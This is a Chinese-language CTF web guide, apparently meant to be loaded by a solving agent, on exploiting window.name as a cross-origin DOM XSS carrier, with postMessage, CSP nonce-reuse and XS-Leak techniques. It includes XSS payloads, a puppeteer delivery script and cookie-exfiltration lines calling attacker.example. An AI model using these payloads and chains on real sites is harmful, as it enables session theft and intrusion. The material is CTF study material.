---
title: "CTF Web - window.name 与跨源载体：DOM XSS 的持久化跳板"
categories: ["web"]
topics:
  - "window.name 跨源保留语义与 2MB 级载荷"
  - "location.name 回填、postMessage 与 opener 的信任边界"
  - "CSP nonce 绕过与脚本小工具复用"
  - "绕过 HttpOnly 的会话侧信道与 XS-Leak 组合"
signals:
  - "页面有 window.name 读取后再 innerHTML/eval/写入 location 的代码路径"
  - "存在 iframe/frame 且父页用 postMessage 收数据未校验 origin，或脚本里出现 window.open 回传"
  - "含 nonce 的 script 标签与服务端回显的 name 参数同页出现"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Web - window.name 与跨源载体：DOM XSS 的持久化跳板

> **适用版本**：Chrome 90+ / Firefox 90+ / Safari 15+，CSP Level 2–3，Trusted Types 生效于 Chromium 83+
> **最后更新**：2026-12-10
> **覆盖**：window.name 跨源保留、六类 DOM sink、载荷编码、跨源投递、CSP nonce 复用、XS-Leak 侧信道
> **参考**：HTML Living Standard、Content Security Policy Level 3、Fetch Standard、Trusted Types 规范、XS-Leaks Wiki

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- `window.name` 不在文档里，而在浏览上下文里；换源、换文档、过 302 都不清空，这是它比 cookie 更适合当载荷寄存器的原因。
- 只要 sink 存在，name 就是"免费"的跨页通道：输入校验点常常只盯 URL 参数和表单，完全不看 name。
- 反射型入口被 WAF 或白名单挡住时，name 载体往往还能走通，因为它根本不经过请求。
- 跨源不等于不可达，投递只需一次导航；可读性才是需要单独证明的那一环。
- 看到 `window.name` 后紧跟 `innerHTML`、`eval`、`document.write`、`location`，说明存在把 name 当 HTML 或代码的信任错误，下一步用 devtools 全局搜索确认上游写入点。
- 看到 `<iframe>`/`<frame>` 配 `postMessage`，说明存在跨窗口数据通道，下一步查 `event.origin` 是否校验、`targetOrigin` 是否写成 `*`。
- 看到带 `nonce` 的 `<script>`，说明页面靠 CSP 白名单执行，下一步确认 nonce 是否固定、是否可在注入里原样复用。
- 看到 `window.open(...)` 回传、`opener.` 读写或 `document.domain =`，说明存在窗口引用链，下一步确认目标是否信任了未校验的 opener。
- 看到 `location.name` 或 `window.name = location.search` 这类"回填"代码，说明 URL 数据被搬进 name 再消费，下一步跟这条赋值链走到 sink。
- 复现基线：本地起一个 attacker 页面，先证明 name 能穿过一次导航，再谈绕过 CSP；顺序反过来会浪费大量时间。
- 先分清"写 name 的人"与"读 name 的人"是否同一文档：同文档时它只是普通变量，跨文档才有价值。
- 再确认 sink 的落地位置：HTML 上下文、JS 上下文、URL 上下文，三者的载荷形态完全不同。
- 最后看 CSP：没有 nonce 也没有 `unsafe-inline` 时，优先找 external script 与 gadget，别硬碰内联。
- 写入点可能在服务端模板，也可能在 SPA 路由里，两种都要跟到最终那次赋值。

## 核心知识点

### 1. window.name 的跨源保留语义

- `window.name` 是 Window 接口的属性，值挂在**浏览上下文（browsing context）**上，而不是挂在 Document 上，所以文档销毁、换源都不影响它。
- 同一标签页从 A 站导航到 B 站后，B 站脚本读到的 `window.name` 仍是 A 站写入的字符串，这条链不依赖任何同源权限。
- `window.open(url, 'foo')` 里的 `foo` 会成为新上下文的初始 name；反过来，`target="_blank"` 打开的新窗口 name 为空串，不继承 opener 的 name。
- 已存在的命名窗口会被复用：`<a target="foo">` 或 `window.open(url, 'foo')` 命中同名窗口时只执行导航，name 不被重置，于是"投递一次、多次触发"成立。
- iframe 的 name 由 `<iframe name>` 属性初始化；同源父页可用 `frames[0].name` 直接读，跨源时该 WindowProxy 不暴露 name，只能等子页自己回传。
- 容量上限是浏览器实现细节：Chrome 与 Firefox 都在 2MB 量级，超限后可能是截断、抛异常或静默丢弃，实战按单段不超过 1MB 设计。
- 计数单位按字符还是按字节因实现而异，中文与 emoji 会放大实际占用，载荷优先 ASCII 加 Base64。
- name 里可以放完整 HTML 文档，也可以放任意纯文本；它本身不做 HTML 解析，危险只发生在你把它交给 sink 的那一刻。
- 它是可枚举、可覆盖的普通字符串属性，`Object.defineProperty(window, 'name', {set(v){debugger}})` 能抓到所有写入点，是定位链路的利器。
- 存储分区、隐私模式都不影响 name 的跨导航保留；跨站 cookie 分区影响的只是侧信道的可观测面。
- 服务端与 WAF 完全看不到 name，它是纯客户端状态，日志类防护对这条链无效。
- 与 `sessionStorage` 的关键差别：name 不需要同源，导航即传递；代价是无法监听变化，只能靠加载时序或轮询。
- 多个标签页即便同源也各自独立，name 不共享；共享的只有同一浏览上下文内的连续导航。
- `name` 与 `target` 共用同一个命名空间：`<a target>`、`<form target>`、`window.open` 第二参数与 `window.name` 指向同一个"窗口名"。
- 命名窗口关闭后名字释放，再开同名窗口是全新上下文（name 为空），复现时注意窗口生命周期。
- `window.open('', 'x')` 能在不加载新文档的前提下"领养"已存在的命名窗口，拿到 WindowProxy 后再读写。
- 顶层与 iframe 的 name 互相独立，子帧里的 name 不会冒泡到父帧，跨帧传递必须显式赋值。
- `location` 没有 `name` 属性，代码里出现 `location.name` 通常得到 `undefined`，真正的回填发生在 `window.name = location.search` 这类赋值上。

### 2. 常见 sink 与执行上下文

- `document.write(window.name)`：边写边解析，能直接落 `<script>`，是最强的一类 sink。
- `document.write(location.name)` 多半是笔误：多数内核里 `location.name` 为 `undefined`，真正生效的是同页把 URL 数据回填进 `window.name` 的那段代码。
- `innerHTML = window.name`：不执行 `<script>`，但 `onerror`、`onload`、`<svg>` 载荷可用，且受 Trusted Types 约束。
- `eval(name)` 与 `new Function(name)`：把 name 当 JS 源码，需要 `unsafe-eval`，否则被 CSP 直接拦。
- `setTimeout(name, 0)` / `setInterval(name, n)`：字符串参数等价于 eval，同样受 `unsafe-eval` 约束，常被误认为安全。
- `$('x').html(name)`、`$(name)`：jQuery 的 `.html()` 走 innerHTML；`$(name)` 若以 `<` 开头会创建元素，`onerror` 可触发。
- `location = name` / `location.href = name`：name 为 `javascript:` 伪协议时在当前上下文执行，`script-src` 会参与裁决。
- `el.setAttribute('src', name)`、`<script src=name>`：把 name 当 URL，配合可控 CDN、JSONP 或 `data:` 使用（取决于 CSP 是否放行）。
- `new Worker(name)` / `importScripts(name)`：Worker 继承创建者的 CSP，`blob:` 与 `data:` 常被 `worker-src` 拦，先看响应头。
- `insertAdjacentHTML`、`outerHTML`、`srcdoc`：同属 HTML 解析上下文；`srcdoc` 的源为父源，能拿到同源执行权。
- `document.title = name` 本身不执行，但会被历史记录、分享卡片、截图工具二次消费，适合作为组合 gadget 的一环。
- `document.domain =` 放宽后，兄弟子域窗口互读 name，这是把单点注入放大成跨站影响的关键动作。
- 判读执行上下文：HTML 解析上下文里 `<script>` 与事件属性行为不同，JS 上下文只认语法合法；先确定是哪一类再选载荷。
- 定位技巧：在 devtools 全局搜索 `\.name`，配合 `Object.defineProperty` 打桩，比盲读压缩代码快得多。
- `document.open()` 后 `write` 会清空文档并重建执行环境，但仍继承当前 CSP，属于"清场重来"型 sink。
- `DOMParser` 解析出的文档不执行脚本，可当"先解析后搬运"的中间态，是过滤绕过的常客。
- React 的 `dangerouslySetInnerHTML`、Vue 的 `v-html` 等价于 innerHTML，框架不会替你转义。
- `el.textContent = name` 安全；一旦换成 `el.innerHTML` 或 `el.outerHTML`，语义立刻变成解析。
- `form.action = name`、`a.href = name` 属 URL 上下文，`javascript:` 方案要看 `script-src` 是否放行。

### 3. 载荷构造与编码

- 单段 JSON 最常见：目标代码 `JSON.parse(window.name)` 后取 `html` 字段拼进 DOM，载荷就要写成合法 JSON 对象。
- 多段数据用分隔符：`|`、`\x00`、`\n` 都行，但要以目标侧 `split` 的实际写法为准，分隔符选错会整段错位。
- UTF-16 是个坑：name 是 DOMString，长度上限按字符还是字节因实现而异，中文会提前触顶，尽量纯 ASCII。
- 需要放二进制或富文本时先 Base64，再在目标上下文里 `atob` 还原；注意 `atob` 结果是 Latin-1 字符串，中文要二次转码。
- 把完整 HTML 文档塞进 name，是"跨域取数"的经典用法：数据进 name，导航到可控页再读出来，全程不经过网络。
- JSON 里的 `</script>` 要写成 `<\/script>`，尖括号可先转成 `\u003c`，规避服务端关键字过滤。
- 引号与反引号按上下文选：HTML 属性里用 `"` 会截断，JS 字符串里需要转义 `\`，先确定落地位置再拼。
- 长度压到 1MB 以内，留出目标页包装（前缀、后缀、包装对象）的余量，别贴着浏览器上限投递。
- 若目标对 name 做长度截断，把关键执行片段放最前面，尾部放不影响执行的注释或填充。

```js
// 单段 JSON：目标 JSON.parse 后取 html 字段
window.name = JSON.stringify({html: '<img src=x onerror=alert(1)>'});
// 多段：首段是类型标记，次段是数据，与目标 split 逻辑对齐
window.name = 'html|<svg onload=alert(1)>';
const [kind, data] = window.name.split('|');
```

- 若目标把 name 当整体字符串比较（`name === 'ok'`），就塞不进结构化数据，先找第二条读取路径。
- 分隔符要选目标 `split` 里不会出现的字符；NUL 在多数 JS 字符串里可用，但会被某些代理截断。
- 需要携带引号时优先写 `\x22` 与 `\x27`，避免在服务端模板与浏览器之间被二次解码。

### 4. 跨源投递与回读

- 最省事的投递是让 attacker 页自己导航：先写 `window.name`，再 `location = '//victim/...'`，一次跳转就把载荷送进目标上下文。
- 需要保留 opener 时用 `window.open('about:blank')` 先拿到同源空白窗口，写入 name 再改 `w.location`，目标页加载时 name 已就位。
- 跨源 WindowProxy 不暴露 name，别在 attacker 页直接读 `w.name`；回读必须先把窗口导航回同源页面，这正是 window.name transport 的原始形态。
- `frames[0].name` 只在同源时可读；跨源 frame 需要用 `postMessage` 让子页主动上报，或利用子页自身把数据写进 name 后再导航。
- `postMessage` 的信任边界有两个缺口：收端不校验 `event.origin`，发端把 `targetOrigin` 写成 `*`，任一出现即可注入。
- `event.source` 也常被忽略，攻击者可以让受害页把消息回给任意窗口，形成双向信道。
- `opener` 同理：`window.opener.postMessage(data, '*')` 与 `opener.name = ...` 都假定 opener 可信，命名窗口复用让这个假设经常落空。
- 投递时机要卡在 `DOMContentLoaded` 之前：目标脚本若在解析阶段读 name，晚一步就吃到空值。
- 用 `iframe` 投递时，父页对子帧 `location` 的跨源写入受限，但给 `src` 赋值可用，效果等价。
- `rel="noopener"` 会切断 opener，链就断了；`rel="opener"` 与浏览器默认行为要分别验证。
- 回读失败的常见原因是窗口在导航回同源前就被关闭，脚本里要等 `load` 事件再读。

```html
<script nonce="r4nd0m">
  // attacker 页：先同源占位，再一次性导航投递
  const w = window.open('about:blank');
  w.name = '<img src=x onerror=alert(document.domain)>';
  w.location = '//victim.example/vuln';
</script>
```

### 5. CSP 交互与 gadget 复用

- 内联被禁但存在 nonce 时，nonce 就是通行证：同一响应的所有 `<script>` 共享同一个值，拿到一次即可在注入里原样复用。
- nonce 若由服务端按请求随机生成，仍可能通过同页其它 script 的文本节点、`data-*` 属性或错误页回显泄露。
- `script-src` 允许的 CDN 上找 gadget：JSONP 回调、Angular 的 `ng-app`、jQuery 的 `.html()` 都是现成的执行原语。
- `strict-dynamic` 会忽略 host 白名单，只认带 nonce 或由已信任脚本创建的节点，此时优先找可创建 script 的 gadget。
- `base-uri` 未限制时，注入 `<base href>` 能把相对路径的 script 指向攻击者域，属于绕过 `script-src` 的经典手法。
- `require-trusted-types-for 'script'` 会让 `innerHTML`、`document.write`、`insertAdjacentHTML` 直接抛 TypeError，只剩策略放行的 TrustedHTML 与未受管的 sink 可用。
- DOM clobbering 通常覆盖的是 `document.<id>` 与全局变量；`name` 是 Window 自身的 IDL 属性，一般不会被命名访问覆盖，遇到"name 被覆盖成对象"的题先在控制台验证运行时类型。
- 可 clobber 的间接链仍然存在：`window.frames['x']`、`document.forms.name`、`el.dataset` 都可能被注入的节点替换，从而让 name 的读取路径返回 HTMLCollection 而不是字符串。
- `nonce` 有"隐藏"语义：`getAttribute('nonce')` 在新规范下返回空串，但 `el.nonce` 仍能取到真值，注入代码要走属性外路径才拿得到。
- 同时存在 `script-src-elem` 时它覆盖 `script-src`，判断脚本能否执行要先看更具体的指令。
- 内联事件属性与 `javascript:` 都算 inline，只有 nonce 或 hash 才放行；`unsafe-hashes` 只为指定哈希开口子。
- CDN gadget 的典型形态：JSONP 端点、Angular 的自动引导、jQuery 的二次解析，选哪个取决于白名单域。
- `wasm-unsafe-eval` 放行 WebAssembly，但不等于放行 `eval`，两者别混。
- `Content-Security-Policy-Report-Only` 不拦截只上报，用它确认策略的真实覆盖范围。
- 多个 CSP 头取交集，任一策略拒绝即失败；漏看第二个响应头是常见误判。

### 6. 会话侧信道与 XS-Leak

- HttpOnly 让 `document.cookie` 读不到会话，但只要应用把 token 副本写进 name（或写进可读的 storage），name 的跨导航保留就成了绕过点。
- 回读路径固定：受害页把 token 写进 name，攻击者让该窗口跳回自己的域，再读 `window.name`，全程不触发 CSP。
- XS-Search 利用搜索接口的命中数差异：结果条数、响应长度、`onload` 时序都能编码一位信息，逐位还原搜索词或凭据。
- `performance.now()` 与资源条目能放大时序差，配合 `fetch` 的错误分支可以判断"资源是否存在/是否被缓存"。
- 缓存探测要谨慎：Chrome 的缓存分区让跨站资源探测失效，同站或同顶层站点的场景才成立。
- `document.referrer` 与 name 组合可判定登录态：登录页跳转携带的 referrer、跳转后 name 是否被写入，两者一起构成布尔预言机。
- `window.length`（frame 数）与 `window.closed` 也是廉价预言机，登录后渲染不同组件数量会直接反映在这里。
- CSP 的 `report-uri`/`report-to` 可当带外信道：让被拦的载荷触发报告，报告体里带攻击者想外带的数据。
- 时序测量要采样：单次不可靠，取几十次的中位数并剔除离群值，再定阈值。
- `iframe.onload` 的差异来自错误页与正常页的体积差，先量基线再选判据。
- `event.source` 能标识"哪个窗口在问"，但它同样可被伪造，不能当鉴权。
- `no-cors` 请求拿不到响应体，但 `type: 'opaque'` 仍能给出"成功/失败"这一位，用于存在性探测。
- `onerror` 与 `onload` 的先后顺序也是信号，资源 404 与 200 的分支不同。
- 跨站读取 `window.length` 仍可行，但需要用户激活的弹窗会打断自动化，先确认交互要求。
- 外带优先 `fetch(..., {keepalive: true})` 或图片请求，避免页面卸载把请求掐断。

## 攻击链与解题流程

- 五步固定：定位 → 复现 → 最小载荷 → CSP 对齐 → 外带；每一步的失败分支比成功路径更有信息量。
- 命令里的 `$TARGET` 换成实际目标，请求统一走 Burp 或 mitmproxy，便于回放与改包。

### Step 1：定位 sink 与可控入口

**目的**：确认 name 被谁读取、流向哪个危险 API，判断落地在 HTML 上下文还是 JS 执行上下文。
**命令**：`grep -rEn "window\.name|location\.name|frames\[[0-9]+\]\.name" . --include=*.js | grep -Ei "innerHTML|eval|write|html\(|src"`
**失败分支**：源码被压缩或打包时 grep 不到，改用 devtools 全局搜索（Ctrl+Shift+F）或 sourcemap 还原后再搜。

### Step 2：本地复现一次投递

**目的**：在可控浏览器里证明 name 能穿过一次导航并被 sink 消费，排除"目标页初始化时清空 name"。
**命令**：`node repro.js`（puppeteer 里先 `page.evaluate` 写 name，再 `page.goto` 目标页，最后取 `page.content()`）
**失败分支**：name 被目标脚本重置为空串时，改走 302 跳转、`history.back()` 或命名窗口复用，让写入发生在导航之后。

### Step 3：构造最小可执行载荷

**目的**：先在目标域执行 `alert(document.domain)`，确认上下文正确，再考虑外带数据。
**命令**：`node -e "console.log(encodeURIComponent('<img src=x onerror=alert(document.domain)>'))"`
**失败分支**：尖括号被过滤就换 `<svg onload>`、`\u003c` 编码或 `javascript:` 伪协议；仍失败则说明 sink 只接受纯文本。

### Step 4：对齐 CSP 与编码约束

**目的**：判断注入能否真正执行——内联是否被 nonce 放行、是否需要外部脚本或 gadget。
**命令**：`curl -sIk "$TARGET" -D - | grep -i "content-security-policy\|nonce\|report"`
**失败分支**：无 nonce 可复用时退到 `base-uri` 劫持、白名单域 gadget 或 DOM clobbering，别在 `unsafe-inline` 上死磕。

### Step 5：回传证据与外带

**目的**：把 flag 或会话数据读出并证明影响面，同时保留最小可复现证据。
**命令**：`python3 -m http.server 8000`（攻击者侧接收 `fetch('//attacker.example/?c='+btoa(document.cookie))`）
**失败分支**：出网被封时把结果写进 `location.hash` 或 `document.title` 人工带回，或用 CSP 报告端点做带外。

## 常见变体与绕过

- **自导航投递**：attacker 页写 name 后 `location` 跳目标，载荷随浏览上下文继承；判据是目标页无任何 name 初始化赋值。
- **命名窗口复用**：`<a target="x">` 反复命中同一窗口，name 只写一次却多次触发；判据是页面存在固定 target 名或 `window.open(url,'x')`。
- **302 中转**：跳转链中 name 不受影响，可绕过只检查首跳参数的逻辑；判据是存在重定向到白名单域的入口。
- **postMessage 无源校验**：收端只用 `event.data`，`origin` 未比对；判据是 `addEventListener('message', ...)` 里没有 `event.origin` 判断。
- **`targetOrigin="*"` 泄露**：发端把敏感数据广播给任意源；判据是 `postMessage(x, '*')` 且 x 含 token 或用户数据。
- **srcdoc 同源执行**：`iframe.srcdoc` 继承父源，能做同源读写；判据是页面动态设置 `srcdoc` 且内容可控。
- **nonce 复用**：注入的 `<script>` 带上页面已有 nonce 即可执行；判据是 nonce 在响应中固定、可被同页数据带出。
- **`document.domain` 放宽**：兄弟子域互读窗口，把 XSS 扩到整个父域；判据是脚本里出现 `document.domain =`。

## 工具与脚本模板

- **devtools 控制台**：`window.name = '<img src=x onerror=alert(1)>'` 后手动导航，验证 name 是否被目标消费，最省时的第一步。
- **puppeteer 脚本**：`page.evaluate` 写 name、`page.goto` 投递、`page.content` 收结果，可脚本化批量试载荷与编码。
- **双窗口模型**：`window.open('about:blank')` 拿同源引用，写完 name 再改 `location`，用于需要保留 opener 的场景。
- **Burp 代理**：拦截并改 `Location` 头，把 302 目标换成 attacker 页，观察 name 在跳转链中的存活。
- **postMessage 伪造**：控制台向 `frames[0]`、`opener` 发消息，遍历 `targetOrigin` 为 `*` 的路径，构造注入。
- **CSP 报告收集**：起一个收集端点监听 `report-uri`，既能验证拦截点，也能当带外信道。
- **`fetch` 外带**：`fetch('//attacker/?c='+encodeURIComponent(data), {mode:'no-cors'})`，无 CORS 也能送达。
- **sourcemap 还原**：`npx source-map-cli` 或 devtools 的 Sources 面板还原压缩代码，找回 name 的读取链。
- **`document.domain` 迁移**：在控制台临时放宽域，验证父子窗口能否互读，快速判断跨子域可行性。
- **XS-Search 计时**：用 `performance.now()` 包裹 `fetch` 或 `iframe.onload`，统计命中与未命中的分布差。
- **`page.setContent` 快验**：puppeteer 里直接注入 HTML 验证 `srcdoc`、`innerHTML` 行为，跳过真实站点加载延迟。
- **隔离用户目录的 Chrome**：`--user-data-dir` 搭配开放策略的本地实例验证跨源写入假设，仅限本地实验。

```js
const puppeteer = require('puppeteer');
(async () => {
  const b = await puppeteer.launch({headless: 'new'});
  const p = await b.newPage();
  await p.evaluate(() => { window.name = '<img src=x onerror=alert(1)>'; });
  await p.goto('//victim.example/vuln', {waitUntil: 'domcontentloaded'});
  console.log(await p.evaluate(() => window.name));
  await b.close();
})();
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 本地写了 name，目标页读到空串 | 目标脚本在 load 时把 name 重置 | 改为导航后再写，或用命名窗口复用绕开初始化 |
| 注入的 `<script>` 不执行 | HTML 解析上下文里 innerHTML 不跑脚本 | 换 `document.write`、`srcdoc` 或事件属性载荷 |
| 载荷被 CSP 拦在控制台 | 缺少 nonce 或 `unsafe-inline` | 复用同页 nonce，或找白名单域 gadget |
| `atob` 后中文乱码 | `atob` 只还原 Latin-1 | 二次 `decodeURIComponent(escape(...))` 或改传 UTF-8 字节 |
| 超长 name 被截断 | 触到 2MB 级实现上限 | 压缩载荷、拆分多段、Base64 后再压 |
| 跨源读 `w.name` 得到 undefined | 跨源 WindowProxy 不暴露 name | 先把窗口导航回同源再读，或让子页 postMessage 上报 |

- 验证：在目标页控制台执行 `typeof window.name` 与 `window.name.length`，确认写入值真的落到了浏览上下文。
- 验证：断网后重放整条链，若仍能触发，说明载荷不依赖外部资源，链路是干净的。
- 验证：换一个浏览器内核复跑，确认 2MB 上限与 `javascript:` 伪协议行为没有差异。
- 验证：检查响应头里的 CSP 与 `require-trusted-types-for`，再决定用 innerHTML 还是 `document.write`。
- 验证：用 `document.readyState` 与断点确认目标读取 name 的时机，早于或晚于写入会得到相反结论。

## 进阶方向

- 深挖 nonce 的生成与复用边界：同一响应内多 script、缓存命中、错误页回显分别会不会泄露 nonce。
- 研究 `strict-dynamic` 下的 gadget 搜索方法论：哪些库能在无内联、无 host 白名单时创建可执行脚本。
- 量化 `window.name` 在各内核的真实容量与截断行为，建立可复现的上限表，用于载荷预算。
- 把 XS-Leak 从单比特扩到多比特：搜索词、凭据长度、登录态三者如何用同一预言机同时编码。
- 跟踪缓存分区与 `fetch` 元数据对侧信道的削弱，评估同站场景下还有哪些探测面存活。
- 研究 Trusted Types 的绕过史：`srcdoc`、`DOMParser`、`createContextualFragment` 在策略下的实际行为。
- 研究跳转与 `Location` 头在 name 保留上的边界：哪些重定向会重建浏览上下文。

## 参考来源

- HTML Living Standard：browsing context 的 name 语义与跨源 WindowProxy 属性白名单
- Content Security Policy Level 3：nonce、`strict-dynamic`、`trusted-types` 指令的执行模型
- Fetch Standard：导航、重定向与浏览上下文销毁对客户端状态的影响
- Trusted Types 规范：`innerHTML`、`document.write` 等 sink 的类型强制与策略钩子
- XS-Leaks Wiki：跨站探测手法分类与浏览器侧缓解
- PortSwigger Web Security Academy：DOM XSS 与 postMessage 信任边界章节
